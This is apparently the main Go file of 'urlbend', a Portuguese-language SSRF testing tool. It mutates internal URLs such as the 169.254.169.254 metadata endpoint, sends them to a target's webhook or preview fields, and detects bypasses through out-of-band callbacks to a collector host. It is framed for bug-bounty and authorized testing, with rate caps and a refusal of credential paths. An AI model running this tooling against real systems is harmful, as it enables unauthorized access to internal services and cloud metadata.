package main

import (
	"context"
	"flag"
	"fmt"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
)

const toolName = "urlbend"
const version = "1.0"

type listaFlag []string

func (l *listaFlag) String() string { return strings.Join(*l, ", ") }
func (l *listaFlag) Set(v string) error {
	if v = strings.TrimSpace(v); v != "" {
		*l = append(*l, v)
	}
	return nil
}

type opcoes struct {
	arquivo     string
	url         string
	metodo      string
	cabec       listaFlag
	corpo       string
	inj         listaFlag
	listar      bool
	alvo        string
	oob         string
	oobLog      string
	embutido    bool
	permitido   string
	dnsSufixo   string
	fam         string
	exclui      string
	redir       bool
	redirPort   int
	redirBase   string
	gatilho     string
	espera      time.Duration
	drain       time.Duration
	idCaminho   string
	limpar      bool
	delTpl      string
	cego        bool
	portasStr   string
	pares       string
	rep         int
	rebind      bool
	rebindZ     string
	rate        float64
	conc        int
	timeout     time.Duration
	saida       string
	verbose     bool
	bounty      bool
	soAceita    bool
	marcaAceita string
	marcaRecusa string

	portas  []int
	ancora  int
	fechada int
}

const tetoRate = 20.0

func uso() {
	w := os.Stderr
	fmt.Fprintf(w, `urlbend %s — a mesma URL interna, escrita de 40 jeitos, até o validador aceitar uma

SSRF pelo bypass do validador de URL (CWE-918) + o TOCTOU do redirect/rebinding
(CWE-367). Gera as mutações do destino interno em 17 famílias, manda UMA
requisição de cadastro por candidato e correlaciona cada hit do coletor de volta
ao nonce daquele candidato.

A PROVA é o hit com o nonce da execução — o alvo não faz essa requisição
sozinho. Aceitação (201) não é prova. Nada é enviado antes dos quatro controles:

  C0  o coletor registra a mim mesmo             (senão o defeito é do coletor)
  C1  o IP interno LITERAL é recusado            (senão não há filtro a furar)
  C2  uma URL pública benigna é aceita E CHEGA   (senão a corrida é nula)
  C3  invalid/público/nip.io decidem a CLASSE    (e reordenam a fila)

USO
  urlbend -f <cadastro.txt> -inj <ponto> -alvo <url interna> -oob <base> -oob-log <dir>
  urlbend -u <url> -inj query:<n> -alvo <url interna> -embutido
  urlbend -f <cadastro.txt> -listar          (só lista os pontos marcáveis e sai)

EXEMPLOS
  # webhook de SaaS: o campo endpoint recebe a URL, coletor externo já de pé
  urlbend -f cadastro-webhook.txt -inj json:endpoint \
      -alvo http://169.254.169.254/latest/meta-data/ \
      -oob http://198.51.100.7:8000 -oob-log ./oob-logs -permitido api.alvo.com -rate 5

  # com a cadeia 302 e limpeza dos recursos criados; o gatilho gera o evento
  # que faz o entregador entregar (cadastrar não dispara nada)
  urlbend -f cadastro-webhook.txt -inj json:endpoint -redir -redir-port 8010 \
      -alvo http://127.0.0.1:8080/ -oob http://198.51.100.7:8000 -oob-log ./oob-logs \
      -id json:id -limpar -gatilho 'curl -s -o /dev/null -XPOST https://alvo/v1/events' \
      -espera 90 -drain 600

  # endpoint de preview por GET, coletor e redirecionador embutidos no processo
  urlbend -u 'https://alvo.com/api/preview?src=x' -inj query:src \
      -alvo http://127.0.0.1:8080/ -embutido -redir -json

  # alvo sem egress: oráculo de tempo com par de portas de controle no loopback
  urlbend -u 'https://alvo.com/api/preview?src=x' -inj query:src -cego \
      -alvo http://127.0.0.1:PORT/ -pares 8081,49999 -p 22,3306,6379,8080 -rep 15

FAMÍLIAS
  dec oct hex curto v6map v6alt userinfo sufixo pontofinal unicode encode crlf
  dns esquema porta redirect rebind

FREIO
  -alvo só aceita destino interno por construção (loopback, RFC1918, 100.64/10,
  169.254/16, *.internal, *.local, *.svc.cluster.local) ou um endereço SEU
  declarado em -oob/-redir-base. Não há flag para forçar.
  -rate tem teto duro de %.0f req/s. Uma corrida inteira são ~45 requisições.

FLAGS
`, version, tetoRate)
	flag.PrintDefaults()
}

var pf = func(f string, a ...any) {
	if !jsonOut {
		fmt.Printf(f, a...)
	}
}

func morrer(msg string) {
	if jsonOut {
		emit("end", evt{"ok": false, "count": jsonCount(), "dur_ms": 0, "err": msg})
		jsonFlush()
	}
	fmt.Fprintln(os.Stderr, "erro: "+msg)
	os.Exit(1)
}

func morrerUso(msg string) {
	fmt.Fprintln(os.Stderr, "erro: "+msg+"\n")
	uso()
	os.Exit(2)
}

func main() {
	o := &opcoes{}
	flag.StringVar(&o.arquivo, "f", "", "arquivo com a requisição de cadastro (HTTP cru do Burp ou comando curl)")
	flag.StringVar(&o.url, "u", "", "URL de cadastro (alternativa a -f); combine com -X, -H e -d")
	flag.StringVar(&o.metodo, "X", "", "método, quando se usa -u")
	flag.Var(&o.cabec, "H", "cabeçalho \"Nome: valor\", repetível (com -u)")
	flag.StringVar(&o.corpo, "d", "", "corpo da requisição (com -u)")
	flag.Var(&o.inj, "inj", "onde a URL entra: query:<n>, json:<a.b.c>, form:<n>, header:<N>, body:<marcador>. Repetível")
	flag.BoolVar(&o.listar, "listar", false, "imprime os pontos marcáveis daquela requisição e sai")
	flag.StringVar(&o.alvo, "alvo", "", "destino interno a alcançar (ex.: http://169.254.169.254/latest/meta-data/); aceita o marcador PORT")
	flag.StringVar(&o.oob, "oob", "", "base do coletor OOB (ex.: http://198.51.100.7:8000)")
	flag.StringVar(&o.oobLog, "oob-log", "", "diretório de hits do oobcatch, ou o arquivo NDJSON do oobcatch -json")
	flag.BoolVar(&o.embutido, "embutido", false, "subir coletor+redirecionador no próprio processo e usá-lo como -oob (sem oobcatch)")
	flag.StringVar(&o.permitido, "permitido", "", "host que o validador comprovadamente ACEITA (alimenta userinfo, sufixo, encode)")
	flag.StringVar(&o.dnsSufixo, "dns-sufixo", "nip.io", "resolvedor público usado pela família dns (nip.io, sslip.io, ou a zona do laboratório)")
	flag.StringVar(&o.fam, "fam", "", "só estas famílias (lista por vírgula)")
	flag.StringVar(&o.exclui, "x", "", "excluir estas famílias (lista por vírgula)")
	flag.BoolVar(&o.redir, "redir", false, "subir o redirecionador da cadeia 302 (/h1 → /h2 → -alvo)")
	flag.IntVar(&o.redirPort, "redir-port", 0, "porta do redirecionador/coletor embutido (0 = sorteada)")
	flag.StringVar(&o.redirBase, "redir-base", "", "como o ALVO enxerga o redirecionador (ex.: http://198.51.100.7:8010)")
	flag.StringVar(&o.gatilho, "gatilho", "", "comando disparado após cada cadastro aceito; {{nonce}} é substituído")
	flag.DurationVar(&o.espera, "espera", 30*time.Second, "janela de espera por hits depois do último cadastro")
	flag.DurationVar(&o.drain, "drain", 120*time.Second, "drenagem final: hits tardios continuam sendo correlacionados")
	flag.StringVar(&o.idCaminho, "id", "", "de onde extrair o id do recurso criado: json:<a.b> ou hdr:<Nome>")
	flag.BoolVar(&o.limpar, "limpar", false, "apagar com DELETE cada recurso criado (padrão ligado em -bounty)")
	flag.StringVar(&o.delTpl, "del", "", "URL do DELETE, com {{id}} (padrão: <url de cadastro>/<id>)")
	flag.BoolVar(&o.cego, "cego", false, "alvo sem egress: troca o coletor por oráculo de tempo")
	flag.StringVar(&o.pares, "pares", "", "par de CONTROLE do modo cego: <âncora aberta>,<porta alta fechada>")
	flag.StringVar(&o.portasStr, "p", "22,80,3306,5432,6379,8080,9200,27017", "portas a testar no modo cego")
	flag.IntVar(&o.rep, "rep", 11, "repetições por porta no modo cego")
	flag.BoolVar(&o.rebind, "rebind", false, "opt-in: gerar o candidato de DNS rebinding (exige -rebind-zona)")
	flag.StringVar(&o.rebindZ, "rebind-zona", "", "zona autoritativa SUA, que alterna a resposta com TTL 0 (ex.: rb.exemplo.com)")
	flag.Float64Var(&o.rate, "rate", 5, "requisições por segundo (teto duro de 20)")
	flag.IntVar(&o.conc, "c", 4, "concorrência do worker pool")
	flag.DurationVar(&o.timeout, "timeout", 20*time.Second, "timeout por requisição")
	flag.StringVar(&o.saida, "o", "", "diretório para gravar o par requisição/resposta de cada candidato")
	flag.BoolVar(&o.verbose, "v", false, "listar cada candidato e cada hit no stderr")
	flag.BoolVar(&o.bounty, "bounty", false, "modo bounty: -limpar ligado, path de credencial recusado, gatilho não-GET confirmado")
	flag.BoolVar(&o.soAceita, "so-aceitacao", false, "continuar mesmo sem canal de entrega comprovado, reportando SÓ aceitação")
	flag.StringVar(&o.marcaAceita, "aceita", "", "substring no corpo que marca ACEITAÇÃO (em vez do status)")
	flag.StringVar(&o.marcaRecusa, "recusa", "", "substring no corpo que marca RECUSA mesmo com status 2xx")
	flag.BoolVar(&jsonOut, "json", false, "emitir NDJSON em stdout conforme EVENTOS.md (a saída legível some do stdout)")
	flag.Usage = uso
	flag.Parse()

	if flag.NArg() > 0 {
		morrerUso("argumento posicional inesperado: " + flag.Arg(0))
	}
	if o.arquivo == "" && o.url == "" {
		morrerUso("faltou a requisição de cadastro: use -f <arquivo> ou -u <url>")
	}
	if o.arquivo != "" && o.url != "" {
		morrerUso("-f e -u são mutuamente exclusivos")
	}
	if o.rate > tetoRate {
		fmt.Fprintf(os.Stderr, "aviso: -rate %.0f acima do teto; usando %.0f req/s\n", o.rate, tetoRate)
		o.rate = tetoRate
	}
	if o.rate <= 0 {
		o.rate = 1
	}
	if o.conc < 1 {
		o.conc = 1
	}
	if o.bounty {
		o.limpar = true
	}
	if jsonOut {
		jsonInit()
	}

	base, err := montarBase(o)
	if err != nil {
		morrerUso(err.Error())
	}

	if o.listar {
		pontos := pontosPossiveis(base)
		inicio := time.Now()
		emit("begin", evt{"v": 1, "argv": os.Args[1:], "start": inicio.UTC().Format(time.RFC3339)})
		w := os.Stdout
		if jsonOut {
			w = os.Stderr
		}
		fmt.Fprintln(w, "requisição:", base.resumo())
		fmt.Fprintln(w, "pontos marcáveis (escolha com -inj):")
		for _, p := range pontos {
			fmt.Fprintln(w, "  "+p)
			emit("log", evt{"lvl": "info", "msg": "ponto marcável: " + p})
		}
		if len(pontos) == 0 {
			fmt.Fprintln(w, "  (nenhum: acrescente um parâmetro de query ou um corpo)")
			emit("log", evt{"lvl": "warn", "msg": "nenhum ponto marcável nesta requisição"})
		}
		emit("end", evt{"ok": true, "count": jsonCount(), "dur_ms": time.Since(inicio).Milliseconds(),
			"pontos": len(pontos)})
		jsonFlush()
		return
	}
	if len(o.inj) == 0 {
		fmt.Fprintln(os.Stderr, "erro: faltou -inj. Pontos marcáveis nesta requisição:")
		for _, p := range pontosPossiveis(base) {
			fmt.Fprintln(os.Stderr, "  "+p)
		}
		fmt.Fprintln(os.Stderr, "\nqual campo recebe URL é julgamento — a ferramenta não adivinha.")
		os.Exit(2)
	}
	if o.alvo == "" {
		morrerUso("faltou -alvo: o destino interno que se quer alcançar")
	}

	inicio := time.Now()
	emit("begin", evt{"v": 1, "argv": os.Args[1:], "start": inicio.UTC().Format(time.RFC3339)})

	if err := rodar(o, base, inicio); err != nil {
		emit("end", evt{"ok": false, "count": jsonCount(), "dur_ms": time.Since(inicio).Milliseconds(),
			"err": err.Error()})
		jsonFlush()
		fmt.Fprintln(os.Stderr, "\n"+err.Error())
		os.Exit(1)
	}
	jsonFlush()
}

func montarBase(o *opcoes) (*Req, error) {
	if o.arquivo != "" {
		raw, err := os.ReadFile(o.arquivo)
		if err != nil {
			return nil, err
		}
		r, err := parseEntrada(raw)
		if err != nil {
			return nil, fmt.Errorf("%s: não consegui ler a requisição: %v", o.arquivo, err)
		}
		return r, nil
	}
	d, err := parseDestino(o.url)
	if err != nil {
		return nil, err
	}
	r := &Req{Method: "GET", Scheme: d.Scheme, Host: d.hostPorta(), Path: d.Path, Proto: "HTTP/1.1"}
	if r.Path == "" {
		r.Path = "/"
	}
	for _, h := range o.cabec {
		k, v, ok := strings.Cut(h, ":")
		if !ok {
			return nil, fmt.Errorf("-H precisa do formato \"Nome: valor\": %q", h)
		}
		r.set(strings.TrimSpace(k), strings.TrimSpace(v))
	}
	if o.corpo != "" {
		r.Body = []byte(o.corpo)
		if r.get("Content-Type") == "" {
			ct := "application/x-www-form-urlencoded"
			if strings.HasPrefix(strings.TrimSpace(o.corpo), "{") {
				ct = "application/json"
			}
			r.set("Content-Type", ct)
		}
		r.Method = "POST"
	}
	if o.metodo != "" {
		r.Method = strings.ToUpper(o.metodo)
	}
	return r, nil
}

func rodar(o *opcoes, base *Req, inicio time.Time) error {
	ctx, parar := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer parar()

	ponto := o.inj[0]
	if len(o.inj) > 1 {
		fmt.Fprintf(os.Stderr, "aviso: %d pontos informados; esta versão usa o primeiro (%s)\n", len(o.inj), ponto)
	}
	if _, err := injetar(base, ponto, "http://exemplo.invalid/"); err != nil {
		return fmt.Errorf("-inj %s não se aplica a esta requisição: %v", ponto, err)
	}

	alvoRaw := o.alvo
	portaTeste := ""
	if strings.Contains(alvoRaw, "PORT") {
		portaTeste = "PORT"
		alvoRaw = strings.ReplaceAll(alvoRaw, "PORT", "80")
	}
	dest, err := parseDestino(alvoRaw)
	if err != nil {
		return fmt.Errorf("-alvo inválido: %v", err)
	}
	if o.bounty && caminhoDeSegredo(dest.Path) {
		return fmt.Errorf("FREIO: -alvo aponta para um caminho de CREDENCIAL (%s).\n"+
			"        Alcançabilidade é o que se prova; a chave da AWS de outra empresa é segredo\n"+
			"        de terceiro e o relatório não precisa dela. Use o índice: /latest/meta-data/", dest.Path)
	}

	if o.cego {
		return rodarModoCego(ctx, o, base, dest, ponto, portaTeste, inicio)
	}

	var srv *servidorProva
	if o.embutido || o.redir {
		bind := fmt.Sprintf("0.0.0.0:%d", o.redirPort)
		s, err := novoServidorProva(bind, o.redirBase, o.alvo, o.verbose)
		if err != nil {
			return fmt.Errorf("não consegui subir o servidor embutido em %s: %v", bind, err)
		}
		defer s.fechar()
		srv = s
		if o.redirBase == "" {
			o.redirBase = "http://" + enderecoVisivel(s.porta())
			srv.base = o.redirBase
		}
		if o.embutido && o.oob == "" {
			o.oob = o.redirBase
		}
		fmt.Fprintf(os.Stderr, "servidor embutido em %s (o alvo precisa alcançar %s)\n",
			s.endereco(), o.redirBase)
	}
	if o.oob == "" {
		return fmt.Errorf("faltou -oob (a base do coletor). Sem coletor não há prova nenhuma: " +
			"suba o oobcatch e passe -oob/-oob-log, ou use -embutido")
	}
	coletor, err := parseDestino(o.oob)
	if err != nil {
		return fmt.Errorf("-oob inválido: %v", err)
	}

	meus := []string{coletor.Host, coletor.hostPorta()}
	if o.redirBase != "" {
		if d, err := parseDestino(o.redirBase); err == nil {
			meus = append(meus, d.Host, d.hostPorta())
		}
	}
	if ok, motivo := hostPermitido(dest.Host, meus); !ok {
		return fmt.Errorf("FREIO: %s", motivo)
	}

	var fontes []fonteHits
	if srv != nil {
		fontes = append(fontes, srv)
	}
	if o.oobLog != "" {
		f, err := abrirFonte(o.oobLog)
		if err != nil {
			return err
		}
		fontes = append(fontes, f)
	}
	if len(fontes) == 0 {
		return fmt.Errorf("SEM PROVA POSSÍVEL: -oob foi dado mas -oob-log não.\n" +
			"        A ferramenta não sobe o coletor (isso é o oobcatch) e sem ler os hits dele\n" +
			"        ela só reporta ACEITAÇÃO — que não é prova. Passe -oob-log <dir|ndjson>,\n" +
			"        ou -embutido para o coletor viver neste processo.")
	}
	fonte := &fonteMulti{fontes: fontes}

	col := &coletorHits{fonte: fonte, porNonce: map[string][]Hit{}}
	pararColeta := col.iniciar(ctx)
	defer pararColeta()

	c := &corrida{o: o, ponto: ponto, Hits: col.porNonce}
	c.ger = &gerador{dest: dest, coletor: coletor, permitido: o.permitido,
		dnsSufixo: o.dnsSufixo, redirBase: o.redirBase}
	if o.rebind {
		if o.rebindZ == "" {
			return fmt.Errorf("-rebind exige -rebind-zona <zona sua, autoritativa, com TTL 0>.\n" +
				"        Sem zona verificada o modo não roda — e ele não roda pela metade.")
		}
		c.ger.rebindSuf = o.rebindZ
	}

	env := novoEnviador(base, o)
	if o.saida != "" {
		os.MkdirAll(o.saida, 0o755)
	}

	pf("urlbend %s\n", version)
	pf("cadastro : %s\n", base.resumo())
	pf("ponto    : %s\n", ponto)
	pf("alvo     : %s\n", o.alvo)
	pf("coletor  : %s (%s)\n\n", o.oob, fonte.descricao())

	if err := controleC0(ctx, c, col, coletor); err != nil {
		return err
	}

	if err := controleC1(ctx, c, env, dest); err != nil {
		return err
	}
	if c.SemFiltro {
		return encerrar(c, env, base, inicio, nil)
	}

	if err := controleC2(ctx, c, env, col, coletor); err != nil {
		return err
	}

	if err := controleC3(ctx, c, env, coletor); err != nil {
		return err
	}

	familias := escolherFamilias(o, c.Classe)
	var cands []Candidato
	for _, fam := range familias {
		cs, motivo := c.ger.gerar(fam)
		if motivo != "" {
			c.FamPuladas = append(c.FamPuladas, fam+": "+motivo)
			continue
		}
		for _, cd := range cs {
			if !nonceUnico(cd) {
				c.FamPuladas = append(c.FamPuladas, fam+": o nonce não sobreviveu à mutação (bug da família)")
				continue
			}
			cd.Ponto = ponto
			cands = append(cands, cd)
		}
	}
	emit("filtroclass", evt{"classe": c.Classe, "evidencia": c.Evidencia,
		"familias_uteis": familias, "familias_puladas": c.FamPuladas})
	pf("\nclasse do filtro: %s\n", c.Classe)
	for _, e := range c.Evidencia {
		pf("  %s\n", e)
	}
	pf("\n%d candidatos em %d famílias\n", len(cands), len(familias))
	if len(c.FamPuladas) > 0 {
		pf("puladas: %s\n", strings.Join(c.FamPuladas, "; "))
	}
	pf("\n%-34s %-24s %s\n", "família/papel", "resultado", "url")

	res := env.rodarLote(ctx, cands, o.conc, func(r Resultado) {
		emitirCand(r, "")
		if !jsonOut {
			pf("%-34s %-24s %s\n", r.Cand.rotulo(), veredito(r), cortar(r.Cand.URL, 90))
		}
	})
	c.Res = append(c.Res, res...)

	aceitos := 0
	for _, r := range res {
		if r.Aceito {
			aceitos++
		}
	}
	if aceitos > 0 {
		pf("\naguardando hits por %s...\n", o.espera)
		col.esperar(ctx, o.espera)
	}
	c.avaliar(base, env, col)

	if o.drain > 0 && ctx.Err() == nil {
		pf("\ndrenando por %s (hit tardio ainda promove candidato dado por negativo)...\n", o.drain)
		col.marcarDrain()
		antes := col.total()
		col.esperar(ctx, o.drain)
		if col.total() > antes {
			c.avaliarTardios(base, env, col)
		}
	}
	return encerrar(c, env, base, inicio, nil)
}

func medianaDe(as []*amostra, porta int) float64 {
	for _, a := range as {
		if a.Porta == porta {
			return a.Mediana
		}
	}
	return 0
}

func listaInts(v []int) string {
	var s []string
	for _, x := range v {
		s = append(s, strconv.Itoa(x))
	}
	return strings.Join(s, ",")
}

func prepararCego(o *opcoes, dest destino, marcador string) error {
	if o.pares == "" {
		return fmt.Errorf("-cego exige -pares <âncora aberta>,<porta alta fechada>:\n" +
			"        sem par de CONTROLE não há oráculo, e latência isolada não é medição")
	}
	a, b, ok := strings.Cut(o.pares, ",")
	if !ok {
		return fmt.Errorf("-pares precisa de dois números: <aberta>,<fechada>")
	}
	var err error
	if o.ancora, err = strconv.Atoi(strings.TrimSpace(a)); err != nil {
		return fmt.Errorf("-pares: âncora inválida: %v", err)
	}
	if o.fechada, err = strconv.Atoi(strings.TrimSpace(b)); err != nil {
		return fmt.Errorf("-pares: porta fechada inválida: %v", err)
	}
	for _, p := range strings.Split(o.portasStr, ",") {
		p = strings.TrimSpace(p)
		if p == "" {
			continue
		}
		n, err := strconv.Atoi(p)
		if err != nil {
			return fmt.Errorf("-p: porta inválida %q", p)
		}
		o.portas = append(o.portas, n)
	}
	if o.rep < 5 {
		return fmt.Errorf("-rep %d é pouco para medianas e IQR; use pelo menos 5", o.rep)
	}
	if marcador == "" && dest.Porta == "" {
		return fmt.Errorf("no modo cego o -alvo deve trazer o marcador PORT (ex.: http://127.0.0.1:PORT/)")
	}
	return nil
}

func escolherFamilias(o *opcoes, classe string) []string {
	disp := append([]string(nil), famOrdem...)
	if o.fam != "" {
		disp = nil
		for _, f := range strings.Split(o.fam, ",") {
			f = strings.TrimSpace(f)
			if f != "" {
				disp = append(disp, f)
			}
		}
	}
	if o.exclui != "" {
		fora := map[string]bool{}
		for _, f := range strings.Split(o.exclui, ",") {
			fora[strings.TrimSpace(f)] = true
		}
		var keep []string
		for _, f := range disp {
			if !fora[f] {
				keep = append(keep, f)
			}
		}
		disp = keep
	}
	return filaDaClasse(classe, disp)
}

func veredito(r Resultado) string {
	switch {
	case r.Erro != "":
		return "erro: " + cortar(r.Erro, 20)
	case r.Aceito:
		return fmt.Sprintf("ACEITO %d (%dB, %dms)", r.Status, r.Len, r.MS)
	default:
		return fmt.Sprintf("recusado %d (%dms)", r.Status, r.MS)
	}
}

func cortar(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n-1] + "…"
}

func emitirCand(r Resultado, controle string) {
	e := evt{"fam": r.Cand.Fam, "url": r.Cand.URL, "nonce": r.Cand.Nonce,
		"ponto": r.Cand.Ponto, "aceito": r.Aceito, "status": r.Status,
		"len": r.Len, "ms": r.MS, "papel": r.Cand.Papel}
	if r.Cand.Nota != "" {
		e["nota"] = r.Cand.Nota
	}
	if r.RID != "" {
		e["rid"] = r.RID
	}
	if r.Motivo != "" {
		e["motivo"] = r.Motivo
	}
	if r.Erro != "" {
		e["erro"] = r.Erro
	}
	if controle != "" {
		e["controle"] = controle
	}
	emit("urlcand", e)
}

func enderecoVisivel(porta int) string {
	return "127.0.0.1:" + strconv.Itoa(porta)
}

type coletorHits struct {
	fonte    fonteHits
	mu       sync.Mutex
	porNonce map[string][]Hit
	n        int
	tardios  int
	tardio   bool
}

func (c *coletorHits) iniciar(ctx context.Context) func() {
	fim := make(chan struct{})
	go func() {
		t := time.NewTicker(250 * time.Millisecond)
		defer t.Stop()
		for {
			select {
			case <-ctx.Done():
				c.puxar()
				close(fim)
				return
			case <-fim:
				return
			case <-t.C:
				c.puxar()
			}
		}
	}()
	return func() {
		select {
		case <-fim:
		default:
			close(fim)
		}
	}
}

func (c *coletorHits) puxar() {
	for _, h := range c.fonte.novos() {
		c.mu.Lock()
		c.porNonce[h.Nonce] = append(c.porNonce[h.Nonce], h)
		c.n++
		if c.tardio {
			c.tardios++
		}
		tardio := c.tardio
		c.mu.Unlock()
		e := evt{"nonce": h.Nonce, "hop": h.Hop, "url_pedida": h.Linha, "src_ip": h.SrcIP}
		if h.UA != "" {
			e["ua"] = h.UA
		}
		if len(h.Hdrs) > 0 {
			e["hdrs"] = h.Hdrs
		}
		if tardio {
			e["tardio"] = true
		}
		emit("urlhit", e)
	}
}

func (c *coletorHits) total() int {
	c.mu.Lock()
	defer c.mu.Unlock()
	return c.n
}

func (c *coletorHits) marcarDrain() {
	c.mu.Lock()
	c.tardio = true
	c.mu.Unlock()
}

func (c *coletorHits) esperar(ctx context.Context, d time.Duration) {
	fim := time.After(d)
	t := time.NewTicker(200 * time.Millisecond)
	defer t.Stop()
	for {
		select {
		case <-ctx.Done():
			return
		case <-fim:
			c.puxar()
			return
		case <-t.C:
			c.puxar()
		}
	}
}

func (c *coletorHits) esperarNonce(ctx context.Context, nonce string, d time.Duration) *Hit {
	fim := time.After(d)
	t := time.NewTicker(150 * time.Millisecond)
	defer t.Stop()
	for {
		c.puxar()
		c.mu.Lock()
		hs := c.porNonce[nonce]
		c.mu.Unlock()
		if len(hs) > 0 {
			h := hs[0]
			return &h
		}
		select {
		case <-ctx.Done():
			return nil
		case <-fim:
			c.puxar()
			c.mu.Lock()
			hs := c.porNonce[nonce]
			c.mu.Unlock()
			if len(hs) > 0 {
				h := hs[0]
				return &h
			}
			return nil
		case <-t.C:
		}
	}
}

func encerrar(c *corrida, env *enviador, base *Req, inicio time.Time, rc *resultadoCego) error {
	aceitos, comHit := 0, 0
	for _, r := range c.Res {
		if r.Aceito {
			aceitos++
			if len(c.Hits[r.Cand.Nonce]) > 0 {
				comHit++
			}
		}
	}
	semHit := aceitos - comHit

	if c.o.limpar {
		ctx, cancel := context.WithTimeout(context.Background(), 2*time.Minute)
		for _, r := range c.Res {
			if r.RID != "" && env.apagar(ctx, r.RID, c.o.delTpl) {
				c.Limpos++
			}
		}
		cancel()
	}

	totalHits := 0
	for _, hs := range c.Hits {
		totalHits += len(hs)
	}

	pf("\n")
	pf("─── encerramento ───────────────────────────────────────────────\n")
	pf("candidatos enviados: %d   aceitos: %d   com hit: %d   aceitos SEM hit: %d\n",
		len(c.Res), aceitos, comHit, semHit)
	pf("achados: %d (bypass: %d)   hits totais: %d   recursos apagados: %d\n",
		c.Achados, c.Bypass, totalHits, c.Limpos)
	if rc != nil {
		medidas := len(rc.Aberta.Ms) + len(rc.Fechada.Ms)
		for _, a := range rc.Testadas {
			medidas += len(a.Ms)
		}
		pf("oráculo de tempo: %d medições em %d portas (2 de controle)\n", medidas, len(rc.Testadas)+2)
	}
	if len(c.FamPuladas) > 0 {
		pf("NÃO testado (famílias puladas): %s\n", strings.Join(c.FamPuladas, "; "))
	}
	if c.o.exclui != "" {
		pf("NÃO testado (excluído por -x): %s\n", c.o.exclui)
	}
	if !c.o.rebind {
		pf("NÃO testado: DNS rebinding (-rebind desligado; exige zona autoritativa sua)\n")
	}
	if !c.o.cego {
		pf("NÃO testado: portas internas por oráculo de tempo (-cego desligado)\n")
	}
	if rc != nil && len(rc.SemVer) > 0 {
		pf("NÃO testado: portas sem veredito por sobreposição de IQR: %s\n", listaInts(rc.SemVer))
	}
	if semHit > 0 && c.o.gatilho == "" && !c.o.cego {
		pf("\n%d candidato(s) aceito(s), %d hit(s), e nenhum gatilho foi disparado: se o entregador\n"+
			"é dirigido por evento, este teste mediu apenas o CADASTRO. Use -gatilho.\n", aceitos, comHit)
	}
	if semHit > 0 && !c.o.cego {
		pf("\nLEITURA OBRIGATÓRIA: %d aceitos sem hit é COBERTURA INCOMPLETA, não alvo limpo.\n", semHit)
	}
	if c.Bypass == 0 {
		pf("\nNenhum bypass encontrado NÃO quer dizer seguro: veja acima o que não foi testado.\n")
	}

	fim := evt{"ok": true, "count": jsonCount(), "dur_ms": time.Since(inicio).Milliseconds(),
		"aceitos": aceitos, "hits": totalHits, "aceitos_sem_hit": semHit,
		"espera_ms": c.o.espera.Milliseconds(), "drain_ms": c.o.drain.Milliseconds(),
		"gatilho": c.o.gatilho != "", "limpos": c.Limpos, "classe": c.Classe,
		"achados": c.Achados, "bypass": c.Bypass}
	if len(c.FamPuladas) > 0 {
		fim["familias_puladas"] = c.FamPuladas
	}
	if n := env.rateLimited.Load(); n > 0 {
		fim["rate_limited"] = n
	}
	emit("end", fim)
	jsonFlush()
	return nil
}
